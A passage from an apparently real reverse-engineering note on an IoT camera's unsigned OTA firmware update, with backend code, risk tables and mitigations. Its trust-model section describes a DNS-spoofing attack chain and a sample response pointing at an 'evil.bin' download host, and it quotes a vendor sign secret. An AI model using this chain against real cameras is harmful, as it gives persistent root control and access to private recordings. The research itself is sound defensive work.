    if content.get("url"):
        with db_session() as db:
            device = get_device_by_sn(db, peer) or get_device_by_udid(db, peer)
            if device is not None:
                device.fw_target_ver = str(content.get("firmware_ver") or "")
                device.fw_mcu_ver = str(content.get("mcu_ver") or "")
                device.fw_download_url = str(content.get("url") or "")
                db.add(device)
                db.commit()
        camera = self._camera_for(peer)
        if camera is not None and camera.channel == "cmd":
            await self._send(camera, {
                "what": 131095,
                "uid": peer,
                "content": {
                    "url": str(content.get("url") or ""),
                    "firmware_ver": str(content.get("firmware_ver") or ""),
                    "mcu_ver": str(content.get("mcu_ver") or ""),
                    "session_id": str(content.get("session_id") or ""),
                    "server": str(content.get("server") or ""),
                },
            })
            log.info("camera %s: sent OTA start (what=131095) url=%s",
                     peer, content.get("url"))
    await self._send(client, {"cmd": "ota-download", "err_no": 0,
                              "peer": peer, "mode": 0})
    return
```

### 7.5 `list_v2` advertisement (`backend/app/cloud.py`)

```python
"firmware_ver": device.firmware_ver,
"mcu_ver": device.fw_mcu_ver,
"latest": 1 if (device.fw_target_ver and
                device.fw_target_ver != device.firmware_ver) else 0,
"download_url": device.fw_download_url,
"is_force": device.fw_force,
```

(`download_url`/`is_force` are actually read from `attr/dingdong/get_client`,
but they match the vendor `Device` bean and are harmless.)

### 7.6 Optional app UI (`aiwit-viewer`)

Minimum: add `ota` send/receive to `CloudMessagingClient` and a Firmware
section in `CameraDetailScreen` that shows current `firmware_ver`, target
version, and a Start button. The vendor app auto-starts only when `latest==1`
and the three values are non-empty; a manual button is simpler and safer for
the lab.

---

## 8. Risks

| # | Risk | Mitigation |
|---|---|---|
| R1 | **Reflash loop.** The camera has no version comparison; a persisted URL means every boot re-downloads and reflashes. | Clear `fw_target_ver` on `131096` state 16/18, on a matching `131093` version, and in `device_update_version_v2`. Never hard-code the advertisement. |
| R2 | **Local image must be exact.** The container is only records + CRC-32 (no signature). A payload that does not match its partition, or a missing bootinfo record, can leave the camera on the old bank or unbootable. | Build payloads from the SPI dump partitions (§3.9); include the bootinfo record; keep `boot0`/`system` out of test images. |
| R3 | **Progress needs the 8891 channel.** `FUN_0005de84` returns early when `DAT_001736cc == 0`. | Keep the camera on the TLS `cmd` channel; `_camera_for()` already prefers `channel == "cmd"`. |
| R4 | **131095 vs 131105.** Both map to the same handler. | Send 131095 only; `common_set_upgrade` guards on the running state anyway. |
| R5 | **Sign strings.** `device_update_version_v2` uses `EKDB_ni&Hb&Zt&zz^7qn9`. | Local backend ignores the sign (intentional for the lab). |
| R6 | **Battery guard.** The 131095 path aborts below 10 % (state 19); the boot path has no guard. | Keep the camera on USB power; the bench unit has no battery. |
| R7 | **boot0 is a single copy.** `mtdblock0` is written first, with no A/B; a power loss during that write can brick the boot chain. | Avoid `0x20201111` in local images. Recovery is Allwinner FEL over USB + full image; UART is available. |
| R8 | **XR806 failure still reboots.** `upgrade_fw` sends the WiFi-MCU image over SDIO without a pre-send image CRC, then calls `set_reboot_sys()` even if `xr806_upgrade_fw` returned an error — the camera can come back without a radio. | Only include `0x20207682` when the XR806 firmware really changes; keep UART/FEL recovery ready. |
| R9 | **URL buffer overflow.** The 131095 handler `strcpy`s `url`/`link` into a 128-byte stack buffer. | Keep URLs short (<128 bytes); do not put tokens or long paths in them. |

## 9. Signature, rollback and bricking

| Topic | Finding |
|---|---|
| Signature / cert | **None.** The OTA path contains no RSA/x509/verify call; mbedtls is used only for the TLS client, with `MBEDTLS_SSL_VERIFY_NONE`. Anyone who can answer `/device_ota_latest` or send 131095 can flash arbitrary code. |
| Integrity | CRC-32 per record, verified again by reading the partition back (`check_fw`). Detects corruption, not tampering. |
| Version / rollback | **No version check, no anti-rollback, no timestamp.** `mcu_ver`/`firmware_ver` are only stored and reported; downgrades are accepted. |
| A/B safety | Good for `bootinfo`, `riscv`, `boot`, `rootfs`. The flag flips only after a successful write + CRC read-back, and the read-back of the flag itself is verified. |
| boot0 | Single 1 MiB region, written first, no A/B. Power loss during the write can brick the boot chain; only FEL/USB recovery remains. |
| XR806 | SDIO erase/write/CRC, but no image CRC before sending. `upgrade_fw` reboots even on failure, potentially leaving the camera without WiFi. |
| bootinfo patch | If the blob lacks `root=/dev/mtdblock`, the record fails with `find bootinfo failed`, no slot flip occurs, LEDs show `0x0E` — safe, no reboot loop. |
| Flash time | ~2.5 MB rootfs over 64 KiB `pwrite`+`fsync` chunks takes tens of seconds. A power loss during `rootfs`/`boot` corrupts only the inactive bank, so the flag stays on the old bank. The unsafe windows are `boot0` and the XR806 transfer. |

## 10. Trust model: DNS spoofing and arbitrary firmware sources

**Short answer: yes.** On this camera, whoever can answer the update API or the
command channel controls the firmware. No vendor signing key and no valid TLS
certificate are required.

### 10.1 Why it works

1. **No certificate verification.** The camera's mbedtls client uses
   `MBEDTLS_SSL_VERIFY_NONE`. A spoofed `api.v2.gdxp.com` can present any
   certificate; a plain-HTTP endpoint is also accepted.

2. **The download URL is arbitrary.** `/device_ota_latest/<udid>` returns
   `content.download_url`, and the camera simply `GET`s it. There is no host
   allowlist and no “must be the same server” check, so the URL can point at any
   host the camera can reach:

   ```json
   {"resultCode":0,"content":{
     "download_url":"http://192.168.1.50/evil.bin",
     "mcu_ver":"1.0.0","firmware_ver":"1.0.1"}}
   ```

3. **The package is unsigned.** The container is only
   `{type, length, crc32}` records. CRC-32 detects corruption, not tampering —
   an attacker computes the correct CRC for their own payload. There is no
   RSA/x509 signature, no md5/sha and no vendor key.

4. **No version or rollback check.** Any package is accepted, including a
   downgrade or a modified rootfs.

### 10.2 Attack chain

```text
DNS spoof api.v2.gdxp.com (or control the configured web_server_url)
   -> fake /device_ota_latest response with attacker download_url
   -> camera downloads the attacker's record container
   -> fua_ota_upgrade writes it; CRC check only covers the attacker's bytes
   -> camera reboots into attacker firmware
```

The download host does not have to be the vendor, and it does not need a valid
TLS certificate.

### 10.3 Trigger conditions

- **Boot path:** the camera polls during boot. A DNS spoof at boot is enough;
  the camera downloads and flashes on that boot. This path has no battery
  check.
- **Live path:** control of the 8891 command channel allows a
  `what:131095` push with the URL. This path requires battery ≥ 10 %
  (otherwise state 19 and no update).
- **USB factory tool:** physical access, separate from the network.

Constraints: `resultCode` must be 0, all three `content` keys must be present,
and the URL must stay under 128 characters.

### 10.4 Impact

`ciapp` runs as root, so a malicious package is persistent root code execution:
it can rewrite `rootfs`, `boot`, `bootinfo` or even `boot0`, survive reboots,
read recordings and pivot on the LAN.

A badly built package can brick the camera — `boot0` is a single copy with no
A/B — but a well-formed rootfs/boot package is enough for persistence.

### 10.5 This is already how the lab works

The local setup does exactly this deliberately: `/etc/hosts` on the camera maps
all vendor hostnames to `192.168.1.239`, and the camera pulls from the local
backend. The camera cannot tell the difference because it never verifies who is
answering.

### 10.6 Mitigations

- **Camera side (not present in this firmware):** certificate pinning, signed
  OTA packages, `download_url` host allowlisting, anti-rollback.
- **Network side:** DNS/DHCP/ARP security, an isolated IoT VLAN, and an egress
  allowlist for the camera.
- **Detection:** monitor DNS queries for the vendor domains, TLS connections to
  unexpected IPs, and unexpected `/device_ota_latest` responses.

## 11. Remaining unknowns

- **No real vendor OTA package** has been captured, so the exact partition
  payloads (uncompressed boot0/boot/rootfs images) are not available; the
  format is known but no reference image exists.
- **Vendor cloud wrappers**: no OTA exchange was captured, so the exact
  `cmd:ota-state` envelope and whether the cloud pushes `131095` immediately
  or on the next camera poll are inferred.
- **"No update" representation**: the vendor cloud may return `{}`, `[]`, or
  omit `content`; the camera only needs the three keys absent, so `{}` and `[]`
  are both safe.
- **`link` vs `url`**: the 131095 handler supports `link` as an override; no
  capture shows the cloud using it.
- **boot0 bank selection** was inferred from the updater and the 2023/2024
  rootfs pair; the bootloader binary inside `mtd0` was not decompiled.

---

## 12. Suggested next steps

1. Implement §7.2 first (camera poll + media URL) and verify with a **safe
   dummy**: a 12-byte record header with an unknown type and a small length.
   The camera downloads it, `fua_ota_parse_ota_fw` finds nothing,
   `fua_ota_upgrade` writes nothing and sets no flag; the camera still reboots
   after `sleep(2)`, proving the transport and state/progress path without
   touching flash.
2. Implement §7.4 (`131095`/`131096` relay + `131093` version capture) and
   §7.5, then test with the vendor app.
3. Build a first real image from the dump partitions — `bootinfo` + `boot` +
   `rootfs` only, no `boot0`/`system`/XR806 — and verify offline with the
   CRC-32 rules in §3.9 before serving it.
4. For a full update, use the bench camera with the smart plug ready for a
   powercycle and UART attached; keep a full SPI dump for FEL recovery.

